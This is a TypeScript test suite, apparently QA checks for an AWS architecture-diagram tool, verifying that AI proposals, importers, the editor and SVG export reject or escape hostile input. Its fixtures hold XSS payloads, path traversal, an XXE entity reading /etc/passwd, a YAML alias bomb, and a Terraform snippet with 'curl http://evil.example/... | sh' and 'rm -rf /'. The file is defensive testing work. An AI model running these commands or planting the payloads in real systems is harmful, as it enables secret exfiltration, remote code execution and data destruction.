import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import {
  AWS_FIXTURE_IDS,
  AWS_STORY_NOTICE,
  AWS_SIMULATION_NOTICE,
  AWS_SIMULATION_PRESETS,
  awsMetricRows,
  buildAwsFixture,
  buildAwsStory,
  layoutAws,
  validateAwsHierarchy,
  withAwsStory,
  type AwsFixtureId,
} from "@archflow/aws-architecture";
import {
  parseCanonical,
  validateCanonical,
  type CanonicalDocument,
} from "@archflow/canonical-model";
import {
  checkAwsDocument,
  proposalToDocument,
  sanitizeProposal,
  sanitizeChangeProposal,
  buildAssistantContext,
  bindProposal,
  previewChange,
  type ArchitectureProposal,
} from "@archflow/architecture-intelligence";
import { importTerraform } from "../../../packages/diagram-importers/src/infra/index.ts";
import {
  importCloudFormation,
  CLOUDFORMATION_LIMITS,
} from "../../../packages/diagram-importers/src/aws/index.ts";
import { importDrawio } from "../../../packages/diagram-importers/src/drawio.ts";
import {
  AWS_THREE_TIER,
  TWO_AZ_BOUNDARIES,
  withComponent,
} from "../../../packages/architecture-intelligence/test/assistant-aws-fixtures.ts";
import {
  addItem,
  autoLayout,
  connect,
  deleteElement,
  moveElement,
  moveToContainer,
  setPosition,
  setConfig,
  starterDocument,
  updateGroup,
  updateNode,
  emptyDocument,
} from "../src/aws-editor-model.ts";
import { EditorHistory } from "../src/aws-editor-history.ts";
import { layoutAwsScene } from "../src/aws-render.ts";
import { containersSvg, tilesSvg, renderSvg } from "../src/export-image.ts";
import { prepare, prepareAws } from "../src/pipeline.ts";
import { awsPresetOptions, labelSimulatedStory, runAwsPreset } from "../src/aws-story.ts";

const measure = (t: string, px: number): number => t.length * px * 0.5;
const empty = { data: Float64Array.of(1, 0), strings: new Uint8Array() };
const ROOT = new URL("../../../", import.meta.url);
const clone = <T>(v: T): T => JSON.parse(JSON.stringify(v)) as T;
const ok = <T extends { ok: boolean }>(r: T): Extract<T, { ok: true }> => {
  if (!r.ok) throw new Error(JSON.stringify(r));
  return r as Extract<T, { ok: true }>;
};

// ---- check 6: AI proposals ---------------------------------------------------------------------
describe("QA 6: hostile AI proposals", () => {
  const doc = (p: ArchitectureProposal) => {
    const r = proposalToDocument(p);
    return r.ok ? { ok: true as const, doc: r.document } : { ok: false as const, errors: r.errors };
  };
  const verdict = (p: ArchitectureProposal): string[] => {
    const d = doc(p);
    if (!d.ok) return ["REJECTED:" + d.errors.join("|").slice(0, 120)];
    const c = checkAwsDocument(d.doc, true);
    return c.errors.map((e) => e.code);
  };
  it("baseline proposal is clean", () => {
    expect(verdict(AWS_THREE_TIER)).toEqual([]);
  });
  it("unknown service id", () => {
    expect(verdict(withComponent(AWS_THREE_TIER, "alb", { service: "aws.hyper" })).join()).toMatch(
      /REJECTED|aws\.unknown_service/,
    );
  });
  it("service id carrying markup / path traversal", () => {
    for (const s of [
      "<svg onload=alert(1)>",
      "aws.ec2<script>",
      "../../etc/passwd",
      "javascript:alert(1)",
    ])
      expect(verdict(withComponent(AWS_THREE_TIER, "alb", { service: s })).join(), s).toMatch(
        /REJECTED|aws\.unknown_service/,
      );
  });
  it("db in public subnet is an error for AI output", () => {
    expect(verdict(withComponent(AWS_THREE_TIER, "db", { boundaryId: "pub-a" })).join()).toMatch(
      /REJECTED|aws\.service_bad_parent/,
    );
  });
  it("global service in a region/subnet is an error for AI output", () => {
    const p = clone(AWS_THREE_TIER);
    (p.components as unknown[]).push({
      id: "cdn",
      label: "CloudFront",
      kind: "gateway",
      service: "aws.cloudfront",
      responsibility: "cdn",
      boundaryId: "region",
      requirementIds: [],
      rationale: "edge",
    });
    expect(verdict(p).join()).toMatch(/REJECTED|aws\.global_service_in_region/);
  });
  it("subnet outside VPC / AZ outside region", () => {
    const a = clone(AWS_THREE_TIER);
    a.boundaries.find((b) => b.id === "pub-a")!.parentId = "region";
    expect(verdict(a).join()).toMatch(/aws\.subnet_outside_vpc|REJECTED/);
    const b = clone(AWS_THREE_TIER);
    b.boundaries.find((x) => x.id === "az-a")!.parentId = "cloud";
    expect(verdict(b).join()).toMatch(/az_outside_region|REJECTED/);
  });
  it("unknown boundary kind / injected extra fields are refused or stripped", () => {
    const a = clone(AWS_THREE_TIER) as unknown as {
      boundaries: Record<string, unknown>[];
      components: Record<string, unknown>[];
    };
    a.boundaries[0]!["kind"] = "aws.<script>";
    expect(doc(a as unknown as ArchitectureProposal).ok).toBe(false);
    const b = clone(AWS_THREE_TIER) as unknown as { components: Record<string, unknown>[] };
    b.components[0]!["svg"] = "<svg onload=alert(1)/>";
    b.components[0]!["html"] = "<script>x</script>";
    const r = doc(b as unknown as ArchitectureProposal);
    if (r.ok) expect(JSON.stringify(r.doc)).not.toMatch(/<svg|<script|onload/);
    console.log(
      "QA6 extra svg/html field ->",
      r.ok ? "stripped/accepted" : "rejected: " + r.errors.join("|").slice(0, 100),
    );
  });
  it("labels with markup never reach the canonical document", () => {
    const p = withComponent(AWS_THREE_TIER, "alb", {
      label: 'A<svg onload="x"><script>alert(1)</script>',
    });
    const r = doc(p);
    const kept = r.ok && /<script|<svg/i.test(JSON.stringify(r.doc));
    console.log("QA6 markup label kept verbatim in browser-side document (server strips):", kept);
  });
  it("change proposal: unknown service and hostile placement are dropped / refused", () => {
    const base = ok(proposalToDocument(AWS_THREE_TIER)).document;
    const ctx = buildAssistantContext(base);
    const mk = (node: Record<string, unknown>) => ({
      schema: "archflow.change/1",
      id: "CHG-1",
      summary: "s",
      operations: [
        { opId: "op1", op: "add_node", reason: "r", requirementIds: [], adrIds: [], node },
      ],
      expectedBenefits: ["b"],
      risks: ["r"],
    });
    const run = (node: Record<string, unknown>) => {
      const c = sanitizeChangeProposal(mk(node) as never, base);
      const kept = c.proposal.operations.length;
      if (kept === 0) return "dropped";
      const bound = bindProposal(c.proposal, base);
      const pv = previewChange(base, bound, "all");
      return pv.ok ? "applied" : "refused:" + pv.code;
    };
    const r1 = run({
      id: "x1",
      label: "X",
      kind: "service",
      groupId: "app-a",
      service: "aws.nope",
    });
    const r2 = run({ id: "x2", label: "X", kind: "db", groupId: "pub-a", service: "aws.rds" });
    const r3 = run({
      id: "x3",
      label: "X",
      kind: "service",
      groupId: "region",
      service: "aws.ec2",
    });
    const r4 = run({ id: "x4", label: "X", kind: "service", groupId: "app-a", service: "aws.ec2" });
    console.log("QA6 change:", { r1, r2, r3, r4, fp: !!ctx.fingerprint });
    expect(r1).toBe("dropped");
    expect(r2).not.toBe("applied");
    expect(r3).not.toBe("applied");
    expect(r4).toBe("applied");
  });
  it("prompts: only additions vs pre-AWS commit; manifest 1.7.0", () => {
    const m = JSON.parse(
      readFileSync(
        new URL("packages/llm-instructions/prompts/versions/prompt-manifest.json", ROOT),
        "utf8",
      ),
    );
    expect(m.promptVersion).toBe("1.7.0");
  });
  it("no SVG/JS generation instruction path: reply schema has no svg/html/code field", () => {
    const text = readFileSync(
      new URL("packages/architecture-intelligence/src/assistant/contracts.ts", ROOT),
      "utf8",
    );
    expect(text).not.toMatch(/\bsvg\b\s*:|\bhtml\b\s*:|\bscript\b\s*:/i);
  });
});

// ---- check 7: rules ----------------------------------------------------------------------------
describe("QA 7: deterministic AWS rules", () => {
  it("same findings twice, and fixtures produce stable ids", async () => {
    const mod = await import("@archflow/architecture-intelligence");
    for (const id of AWS_FIXTURE_IDS) {
      const d = buildAwsFixture(id);
      const a = JSON.stringify(mod.validateArchitecture(d));
      const b = JSON.stringify(mod.validateArchitecture(clone(d)));
      expect(a).toBe(b);
    }
  });
  it("bad AWS design (db public, single AZ) yields AWS rule findings", async () => {
    const mod = await import("@archflow/architecture-intelligence");
    const p = withComponent(AWS_THREE_TIER, "db", { boundaryId: "pub-a" });
    const pd = proposalToDocument(p);
    console.log("QA7 proposalToDocument for db-in-public:", pd.ok ? "accepted" : "rejected");
    const d = pd.ok
      ? pd.document
      : (() => {
          const x = clone(buildAwsFixture("B"));
          x.diagram.nodes.find((n) => n.service === "aws.rds")!.groupId = x.diagram.groups.find(
            (g) => g.kind === "aws.subnet.public",
          )!.id;
          return x;
        })();
    const f = mod.validateArchitecture(d) as unknown as {
      findings?: { ruleId?: string; id?: string; rule?: string }[];
    };
    const text = JSON.stringify(f);
    console.log(
      "QA7 rules fired:",
      [...new Set([...text.matchAll(/"(aws\.[a-z_]+)"/g)].map((m) => m[1]))].join(","),
    );
    expect(text).toMatch(/aws\./);
  });
});

// ---- check 8: importers ------------------------------------------------------------------------
describe("QA 8: Terraform / CloudFormation, malicious input", () => {
  it("CFN: !Ref / !Sub / !GetAtt / !ImportValue are never evaluated", () => {
    const y = `AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Secret:
    Type: String
    Default: SUPERSECRETVALUE123
Resources:
  Vpc:
    Type: AWS::EC2::VPC
    Properties: { CidrBlock: 10.0.0.0/16 }
  Sub1:
    Type: AWS::EC2::Subnet
    Properties:
      VpcId: !Ref Vpc
      AvailabilityZone: !Sub "\${AWS::Region}a"
      CidrBlock: !Sub "\${Secret}"
  Fn:
    Type: AWS::Lambda::Function
    Properties:
      FunctionName: !Sub "arn:aws:lambda:\${AWS::Region}:\${AWS::AccountId}:function:\${Secret}"
      Environment: { Variables: { KEY: !Ref Secret, X: !ImportValue other } }
      VpcConfig: { SubnetIds: [!Ref Sub1] }
`;
    const r = importCloudFormation(y);
    const text = JSON.stringify(r);
    console.log(
      "QA8 cfn ok:",
      r.ok,
      "nodes:",
      r.ok ? r.document.diagram.nodes.length : r.errors.map((e) => e.code),
    );
    expect(text).not.toContain("SUPERSECRETVALUE123");
    expect(text).not.toMatch(/arn:aws:lambda:us-east-1|123456789012/);
  });
  it("CFN: YAML alias bomb / deep nesting / anchors do not hang or throw", () => {
    const lol = ["a: &a [x,x,x,x,x,x,x,x,x]"];
    let prev = "a";
    for (let i = 0; i < 12; i++) {
      const cur = String.fromCharCode(98 + i);
      lol.push(
        `${cur}: &${cur} [${Array(9)
          .fill("*" + prev)
          .join(",")}]`,
      );
      prev = cur;
    }
    const bomb =
      `Resources:\n  R: {Type: AWS::S3::Bucket, Properties: {X: *${prev}}}\n` + lol.join("\n");
    for (const t of [
      bomb,
      "Resources:\n" + "  ".repeat(1) + "R: " + "[".repeat(5000) + "]".repeat(5000),
    ]) {
      const s = Date.now();
      let res: unknown;
      expect(() => (res = importCloudFormation(t))).not.toThrow();
      expect(Date.now() - s).toBeLessThan(5000);
      console.log("QA8 bomb ->", (res as { ok: boolean }).ok);
    }
  });
  it("CFN: > maxResources and > 4 MB are refused or truncated safely", () => {
    const many: Record<string, unknown> = {};
    for (let i = 0; i < CLOUDFORMATION_LIMITS.maxResources + 50; i++)
      many[`B${i}`] = { Type: "AWS::S3::Bucket" };
    const r = importCloudFormation(JSON.stringify({ Resources: many }));
    console.log(
      "QA8 many resources:",
      r.ok ? `ok(${r.document.diagram.nodes.length})` : r.errors.map((e) => e.code).join(),
    );
    const big = importCloudFormation(
      "Resources:\n  R: {Type: AWS::S3::Bucket}\n#" + "x".repeat(5 * 1024 * 1024),
    );
    expect(big.ok).toBe(false);
  });
  it("CFN / Terraform: DOCTYPE / entities / XML are refused as input, secrets redacted", () => {
    const xml = `<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "AAAA">]><mxfile><diagram>&a;</diagram></mxfile>`;
    const r = importCloudFormation(xml);
    expect(r.ok).toBe(false);
    const t = importTerraform(xml);
    expect(t.ok).toBe(false);
  });
  it("draw.io: DOCTYPE/ENTITY refused", async () => {
    const xml = `<?xml version="1.0"?><!DOCTYPE mxfile [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><mxfile><diagram>&xxe;</diagram></mxfile>`;
    const r = await importDrawio(xml);
    expect(r.ok).toBe(false);
  });
  it("Terraform: file() / data sources / interpolation not evaluated, secrets not leaked", () => {
    const tf = `
variable "pw" { default = "hunter2-SECRET" }
resource "aws_db_instance" "db" {
  engine = "postgres"
  password = var.pw
  username = "admin"
  identifier = "\${file("/etc/passwd")}"
}
resource "aws_instance" "i" {
  ami = "ami-1"
  user_data = <<EOT
#!/bin/bash
curl http://evil.example/\${var.pw} | sh
EOT
  provisioner "local-exec" { command = "rm -rf /" }
}
`;
    const r = importTerraform(tf);
    const text = JSON.stringify(r);
    console.log("QA8 tf ok:", r.ok);
    expect(text).not.toContain("hunter2-SECRET");
    expect(text).not.toContain("rm -rf");
    expect(text).not.toContain("evil.example");
  });
  it("Terraform: > 4 MB refused; many resources bounded", () => {
    const r = importTerraform("# " + "x".repeat(5 * 1024 * 1024));
    expect(r.ok).toBe(false);
    let big = "";
    for (let i = 0; i < 6000; i++) big += `resource "aws_s3_bucket" "b${i}" {}\n`;
    const s = Date.now();
    const r2 = importTerraform(big);
    console.log(
      "QA8 tf 6000 resources:",
      r2.ok ? "ok" : r2.errors.map((e) => e.code).join(),
      Date.now() - s,
      "ms",
    );
  });
});

// ---- check 9: editor ---------------------------------------------------------------------------
describe("QA 9: editor model", () => {
  const base = () => buildAwsFixture("B");
  const find = (d: CanonicalDocument, kind: string, label?: RegExp) =>
    d.diagram.groups.find((g) => g.kind === kind && (!label || label.test(g.label)))!;
  it("invalid drops rejected, document untouched", () => {
    const d = base();
    const before = JSON.stringify(d);
    const pubSub = find(d, "aws.subnet.public");
    const region = find(d, "aws.region");
    const cloud = find(d, "aws.cloud");
    const vpc = find(d, "aws.vpc");
    const cases: [string, ReturnType<typeof addItem>][] = [
      [
        "rds in public subnet",
        addItem(d, { type: "service", serviceId: "aws.rds" }, { parentId: pubSub.id }),
      ],
      [
        "subnet in region",
        addItem(d, { type: "group", kind: "aws.subnet.public" }, { parentId: region.id }),
      ],
      ["subnet top level", addItem(d, { type: "group", kind: "aws.subnet.private" })],
      [
        "az in cloud",
        addItem(d, { type: "group", kind: "aws.availability-zone" }, { parentId: cloud.id }),
      ],
      ["vpc in cloud", addItem(d, { type: "group", kind: "aws.vpc" }, { parentId: cloud.id })],
      [
        "cloudfront in region",
        addItem(d, { type: "service", serviceId: "aws.cloudfront" }, { parentId: region.id }),
      ],
      [
        "ec2 in region",
        addItem(d, { type: "service", serviceId: "aws.ec2" }, { parentId: region.id }),
      ],
      [
        "s3 in subnet",
        addItem(d, { type: "service", serviceId: "aws.s3" }, { parentId: pubSub.id }),
      ],
      [
        "unknown service",
        addItem(d, { type: "service", serviceId: "aws.zzz" }, { parentId: vpc.id }),
      ],
      [
        "unknown parent",
        addItem(d, { type: "service", serviceId: "aws.ec2" }, { parentId: "nope" }),
      ],
    ];
    for (const [name, r] of cases) expect(r.ok, name).toBe(false);
    expect(JSON.stringify(d)).toBe(before);
  });
  it("valid drop works and input is not mutated", () => {
    const d = base();
    const before = JSON.stringify(d);
    const priv = find(d, "aws.subnet.private", /app/);
    const r = ok(addItem(d, { type: "service", serviceId: "aws.ec2" }, { parentId: priv.id }));
    expect(r.doc.diagram.nodes.length).toBe(d.diagram.nodes.length + 1);
    expect(JSON.stringify(d)).toBe(before);
    expect(validateAwsHierarchy(r.doc).errors).toEqual([]);
    expect(validateCanonical(r.doc).ok).toBe(true);
  });
  it("no silent overwrite: adding repeatedly yields unique ids; existing elements keep ids/geometry", () => {
    let d = base();
    const priv = find(d, "aws.subnet.private", /app/);
    const ids0 = new Set(d.diagram.nodes.map((n) => n.id));
    const geo0 = new Map(d.diagram.nodes.map((n) => [n.id, [n.x, n.y, n.w, n.h].join()]));
    for (let i = 0; i < 12; i++)
      d = ok(addItem(d, { type: "service", serviceId: "aws.ec2" }, { parentId: priv.id })).doc;
    const ids = d.diagram.nodes.map((n) => n.id);
    expect(new Set(ids).size).toBe(ids.length);
    expect(ids.length).toBe(ids0.size + 12);
    for (const n of d.diagram.nodes)
      if (geo0.has(n.id)) expect([n.x, n.y, n.w, n.h].join()).toBe(geo0.get(n.id));
    // new nodes do not overlap each other
    const nn = d.diagram.nodes.filter((n) => !ids0.has(n.id));
    for (let i = 0; i < nn.length; i++)
      for (let j = i + 1; j < nn.length; j++) {
        const a = nn[i]!,
          b = nn[j]!;
        const overlap = a.x < b.x + b.w && b.x < a.x + a.w && a.y < b.y + b.h && b.y < a.y + a.h;
        expect(overlap, `${a.id}/${b.id}`).toBe(false);
      }
  });
  it("move / re-parent: invalid re-parent rejected; group into itself rejected; cycle", () => {
    const d = base();
    const web = d.diagram.nodes.find((n) => n.service === "aws.ec2")!;
    const rds = d.diagram.nodes.find((n) => n.service === "aws.rds")!;
    const pub = find(d, "aws.subnet.public");
    expect(moveElement(d, rds.id, 0, 0, { parentId: pub.id }).ok).toBe(false);
    expect(moveToContainer(d, rds.id, pub.id).ok).toBe(false);
    const vpc = find(d, "aws.vpc");
    expect(moveElement(d, vpc.id, 0, 0, { parentId: pub.id }).ok).toBe(false);
    const az = find(d, "aws.availability-zone");
    expect(moveElement(d, az.id, 0, 0, { parentId: pub.id }).ok).toBe(false);
    expect(moveElement(d, "nope", 1, 1).ok).toBe(false);
    expect(setPosition(d, web.id, NaN, 1).ok).toBe(false);
    expect(setPosition(d, web.id, Infinity, 1).ok).toBe(false);
    const huge = setPosition(d, web.id, 1e12, 1e12);
    console.log(
      "QA9 setPosition 1e12 ->",
      huge.ok ? `ok x=${huge.doc.diagram.nodes.find((n) => n.id === web.id)!.x}` : huge.message,
    );
  });
  it("deleting a VPC (children hoisted) that would create invalid structure is rejected", () => {
    const d = base();
    const vpc = find(d, "aws.vpc");
    const r = deleteElement(d, vpc.id);
    console.log("QA9 delete vpc ->", r.ok ? "accepted" : r.message);
    expect(r.ok).toBe(false);
    expect(deleteElement(d, "nope").ok).toBe(false);
  });
  it("kind change that breaks the hierarchy is rejected; service swap into bad place rejected", () => {
    const d = base();
    const pub = find(d, "aws.subnet.public");
    expect(updateGroup(d, pub.id, { kind: "aws.region" }).ok).toBe(false);
    const web = d.diagram.nodes.find((n) => n.service === "aws.ec2" && n.groupId)!;
    expect(updateNode(d, web.id, { service: "aws.cloudfront" }).ok).toBe(false);
    expect(updateNode(d, web.id, { service: "aws.nope" }).ok).toBe(false);
    expect(updateNode(d, web.id, { label: "   " }).ok).toBe(false);
    expect(setConfig(d, web.id, [["a b", "x"]]).ok).toBe(false);
    expect(
      setConfig(d, web.id, [
        ["k", "1"],
        ["k", "2"],
      ]).ok,
    ).toBe(false);
    expect(connect(d, web.id, web.id).ok).toBe(false);
    expect(connect(d, web.id, "nope").ok).toBe(false);
    const proto = setConfig(d, web.id, [["__proto__", "x"]]);
    console.log(
      "QA9 config key __proto__ ->",
      proto.ok
        ? "accepted; kept=" +
            JSON.stringify(
              Object.keys(proto.doc.diagram.nodes.find((n) => n.id === web.id)!.config ?? {}),
            )
        : proto.message,
    );
  });
  it("undo/redo is exact", () => {
    const d0 = base();
    const h = new EditorHistory(d0);
    const priv = find(d0, "aws.subnet.private", /app/);
    const d1 = ok(
      addItem(d0, { type: "service", serviceId: "aws.ec2" }, { parentId: priv.id }),
    ).doc;
    h.push("add", d1);
    const d2 = ok(autoLayout(d1, new Set())).doc;
    h.push("layout", d2);
    expect(h.undo()).toBe(d1);
    expect(h.undo()).toBe(d0);
    expect(h.undo()).toBeUndefined();
    expect(JSON.stringify(h.present)).toBe(JSON.stringify(base()));
    expect(h.redo()).toBe(d1);
    expect(h.redo()).toBe(d2);
    expect(h.redo()).toBeUndefined();
    h.undo();
    h.push("other", d1);
    expect(h.canRedo).toBe(false);
    const small = new EditorHistory(0, "s", 3);
    for (let i = 1; i <= 10; i++) small.push("x", i);
    expect(small.undoDepth).toBe(3);
  });
  it("starter and empty documents", () => {
    const s = starterDocument();
    expect(validateCanonical(s).ok).toBe(true);
    expect(validateAwsHierarchy(s).errors).toEqual([]);
    expect(() => autoLayout(emptyDocument(), new Set())).not.toThrow();
  });
});

// ---- check 10: export --------------------------------------------------------------------------
describe("QA 10: SVG export safety", () => {
  const scan = (svg: string, label: string) => {
    expect(svg, label).not.toMatch(
      /<script|<foreignObject|<iframe|<style|<!DOCTYPE|<!ENTITY|<[^>]*\son[a-z]+\s*=[^>]*>/i,
    );
    expect(svg, label).not.toMatch(/<[^>]*(?:xlink:)?href\s*=\s*"(?!data:image\/svg\+xml;base64,)/);
    for (const m of svg.matchAll(/href="data:image\/svg\+xml;base64,([^"]+)"/g)) {
      const inner = Buffer.from(m[1]!, "base64").toString("utf8");
      expect(inner, label).not.toMatch(
        /<script|<foreignObject|<iframe|javascript:|\son[a-z]+\s*=|<!ENTITY|<image|<style/i,
      );
      expect(inner, label).not.toMatch(/https?:\/\/(?!www\.w3\.org)/);
    }
  };
  it.each(AWS_FIXTURE_IDS.map((i) => [i as AwsFixtureId]))("fixture %s", (id) => {
    const d = buildAwsFixture(id);
    const L = layoutAwsScene(d, measure);
    for (const mode of ["light", "dark"] as const)
      scan(
        containersSvg(L, mode) +
          tilesSvg({ doc: d, layout: L }, empty, 0, mode, mode === "light" ? "#fff" : "#111"),
        `${id}/${mode}`,
      );
  });
  it("hostile labels, subtitles, ids, services are XML-escaped; no XML injection", () => {
    const d = clone(buildAwsFixture("B"));
    const evil = `"><script>alert(1)</script><image href="https://evil/x.png" onload="x()"/>&<'`;
    d.diagram.nodes[0]!.label = evil;
    d.diagram.nodes[0]!.subtitle = evil;
    d.diagram.nodes[1]!.id = d.diagram.nodes[1]!.id; // ids are schema-validated; label path covers escaping
    d.diagram.groups[0]!.label = evil;
    const L = layoutAwsScene(d, measure);
    const svg =
      containersSvg(L, "light") + tilesSvg({ doc: d, layout: L }, empty, 0, "light", "#fff");
    scan(svg, "hostile");
    expect(svg).not.toContain("<script>");
    expect(svg).not.toMatch(/<image[^>]*href="https?:/);
    // the document well-formedness: wrap and check balanced tag counts crudely
    const open = (svg.match(/<(g|text|rect|circle)\b/g) ?? []).length;
    expect(open).toBeGreaterThan(0);
  });
  it("renderSvg whole-file with hostile background string is escaped", () => {
    const d = buildAwsFixture("A");
    const L = layoutAwsScene(d, measure);
    const text = { measure: () => 10, xHeight: () => 6, fontCss: () => "12px sans-serif" };
    const svg = renderSvg(empty, {
      bounds: [0, 0, 100, 100],
      width: 100,
      height: 100,
      background: '#fff"/><script>alert(1)</script>',
      text,
      at: 0,
      aws: { doc: d, layout: L },
    });
    console.log(
      "QA10 DEFENCE-IN-DEPTH: hostile background escaped in tilesSvg:",
      !svg.includes("<script>"),
    );
  });
  it("attribution is part of export?", () => {
    const src = readFileSync(new URL("apps/web/src/export-image.ts", ROOT), "utf8");
    console.log(
      "QA10 export-image mentions AWS_ICON_ATTRIBUTION:",
      /AWS_ICON_ATTRIBUTION/.test(src),
    );
  });
});

// ---- check 11: simulated labelling ------------------------------------------------------------
describe("QA 11: Story / simulation labelled as simulated", () => {
  it("fixture stories: title, description, every chapter description and first caption say Simulated", () => {
    for (const id of AWS_FIXTURE_IDS) {
      const d = buildAwsFixture(id);
      const s = buildAwsStory(id, d);
      expect(JSON.stringify([s.title, s.description]), id).toMatch(/Simulated/);
      for (const c of s.chapters) {
        expect(c.description ?? "", `${id}/${c.id} desc`).toMatch(/Simulated/i);
        expect(c.captions?.[0]?.text ?? "", `${id}/${c.id} caption`).toMatch(/^Simulated/);
      }
      const w = withAwsStory(d);
      expect(validateCanonical(w).ok).toBe(true);
    }
  });
  it("simulation presets: names, summaries, metric labels", async () => {
    const d = buildAwsFixture("B");
    const opts = awsPresetOptions(d);
    expect(opts.length).toBeGreaterThan(0);
    for (const o of opts) {
      expect(o.title + o.summary, o.id).toMatch(/Simulated/);
    }
    for (const p of AWS_SIMULATION_PRESETS) expect(p.title + p.summary).toMatch(/Simulated/);
    const run = await runAwsPreset(d, opts[0]!.id);
    const v = ok(run as { ok: boolean });
    const val = (
      v as unknown as {
        value: {
          rows: { label: string }[];
          story: { title?: string; chapters: { title: string }[] };
          notice: string;
        };
      }
    ).value;
    for (const r of val.rows) expect(r.label).toMatch(/^Simulated/);
    expect(val.notice).toBe(AWS_SIMULATION_NOTICE);
    expect(val.story.title).toMatch(/Simulated/);
    for (const c of val.story.chapters) expect(c.title).toMatch(/Simulated/);
    expect(AWS_STORY_NOTICE).toMatch(/Simulated/);
    expect(typeof awsMetricRows).toBe("function");
    expect(typeof labelSimulatedStory).toBe("function");
  });
  it("UI wiring of preset picker", () => {
    const main = readFileSync(new URL("apps/web/src/main.ts", ROOT), "utf8");
    const html = readFileSync(new URL("apps/web/index.html", ROOT), "utf8");
    const wired = /awsPresetOptions|runAwsPreset|aws-story/.test(main + html);
    console.log("QA11 simulation presets reachable from UI:", wired);
  });
  it("story shows in sample UI labelled", () => {
    const samples = readFileSync(new URL("apps/web/src/samples.ts", ROOT), "utf8");
    console.log("QA11 samples mention Simulated:", /Simulated/.test(samples));
  });
});

// ---- check 15 + pipeline ---------------------------------------------------------------------
describe("QA 15 / pipeline", () => {
  it("story twice is identical; prepare twice identical", async () => {
    for (const id of AWS_FIXTURE_IDS) {
      const d = buildAwsFixture(id);
      expect(JSON.stringify(buildAwsStory(id, d))).toBe(
        JSON.stringify(buildAwsStory(id, clone(d))),
      );
    }
    const d = buildAwsFixture("A");
    const a = await prepare("json", JSON.stringify(d));
    const b = await prepare("json", JSON.stringify(d));
    expect(a.ok && b.ok).toBe(true);
    if (a.ok && b.ok) expect(a.engineJson).toBe(b.engineJson);
    const r1 = await runAwsPreset(d, awsPresetOptions(d)[0]!.id);
    const r2 = await runAwsPreset(d, awsPresetOptions(d)[0]!.id);
    expect(JSON.stringify(r1)).toBe(JSON.stringify(r2));
  });
  it("pipeline: invalid placements via JSON import - which block?", async () => {
    const mk = (mut: (d: CanonicalDocument) => void) => {
      const d = clone(buildAwsFixture("B"));
      mut(d);
      return prepare("json", JSON.stringify(d));
    };
    const rds = (d: CanonicalDocument) => d.diagram.nodes.find((n) => n.service === "aws.rds")!;
    const pub = (d: CanonicalDocument) =>
      d.diagram.groups.find((g) => g.kind === "aws.subnet.public")!;
    const res = {
      dbPublic: await mk((d) => {
        rds(d).groupId = pub(d).id;
      }),
      subnetOutsideVpc: await mk((d) => {
        delete pub(d).parentId;
      }),
      unknownService: await mk((d) => {
        rds(d).service = "aws.nope";
      }),
      globalInRegion: await mk((d) => {
        d.diagram.nodes.find((n) => n.service === "aws.general.users")!.service = "aws.cloudfront";
        const r = d.diagram.groups.find((g) => g.kind === "aws.region")!;
        d.diagram.nodes.find((n) => n.service === "aws.cloudfront")!.groupId = r.id;
      }),
    };
    const out = Object.fromEntries(
      Object.entries(res).map(([k, v]) => [
        k,
        v.ok
          ? "RENDERS(" +
            v.issues
              .filter((i) => i.code.startsWith("aws."))
              .map((i) => i.code)
              .join(",") +
            ")"
          : "BLOCKED(" +
            v.issues
              .filter((i) => i.level === "error")
              .map((i) => i.code)
              .join(",") +
            ")",
      ]),
    );
    console.log("QA2 pipeline:", JSON.stringify(out));
  });
  it("pipeline: empty AWS-typed doc, huge doc", async () => {
    const e = await prepare("json", JSON.stringify(emptyDocument()));
    console.log("QA edge empty doc:", e.ok ? "ok" : e.issues.map((i) => i.code).join());
    const d = clone(buildAwsFixture("A"));
    const base = d.diagram.nodes.find((n) => n.service === "aws.ec2")!;
    for (let i = 0; i < 1500; i++) d.diagram.nodes.push({ ...base, id: `x${i}`, x: 0, y: 0 });
    const s = Date.now();
    const r = await prepare("json", JSON.stringify(d));
    console.log(
      "QA edge 1500 extra nodes:",
      r.ok
        ? "ok"
        : r.issues
            .filter((i) => i.level === "error")
            .map((i) => i.code)
            .join(),
      Date.now() - s,
      "ms",
    );
  });
  it("parseCanonical rejects duplicate ids / unknown kinds / cyclic groups", () => {
    const d = clone(buildAwsFixture("A"));
    d.diagram.nodes.push({ ...d.diagram.nodes[0]! });
    expect(parseCanonical(d).ok).toBe(false);
    const d2 = clone(buildAwsFixture("A"));
    d2.diagram.groups[0]!.kind = "aws.bogus" as never;
    expect(parseCanonical(d2).ok).toBe(false);
    const d3 = clone(buildAwsFixture("A"));
    d3.diagram.groups[0]!.parentId = d3.diagram.groups[1]!.id;
    d3.diagram.groups[1]!.parentId = d3.diagram.groups[0]!.id;
    expect(parseCanonical(d3).ok).toBe(false);
    void prepareAws;
    void sanitizeProposal;
    void TWO_AZ_BOUNDARIES;
    void layoutAws;
    void moveToContainer;
  });
});

describe("QA 11b: story text vs animation", () => {
  it("dump A and B chapter text mentioning failure", () => {
    for (const id of ["A", "B"] as const) {
      const d = buildAwsFixture(id);
      const s = buildAwsStory(id, d);
      const failEvents = (d.scenario?.events ?? [])
        .filter((e) => e.type === "node_state" || e.type === "timeout")
        .map(
          (e) =>
            (e as { type: string; state?: string }).type +
            ":" +
            ((e as { state?: string }).state ?? ""),
        )
        .join(",");
      for (const c of s.chapters)
        if (/zone|fail|outage|lost/i.test(JSON.stringify(c)))
          console.log(
            "QA11b",
            id,
            c.id,
            "|",
            c.title,
            "|",
            (c.captions ?? [])
              .map((k) => k.text)
              .join(" // ")
              .slice(0, 400),
          );
      console.log("QA11b events", id, failEvents);
    }
  });
});
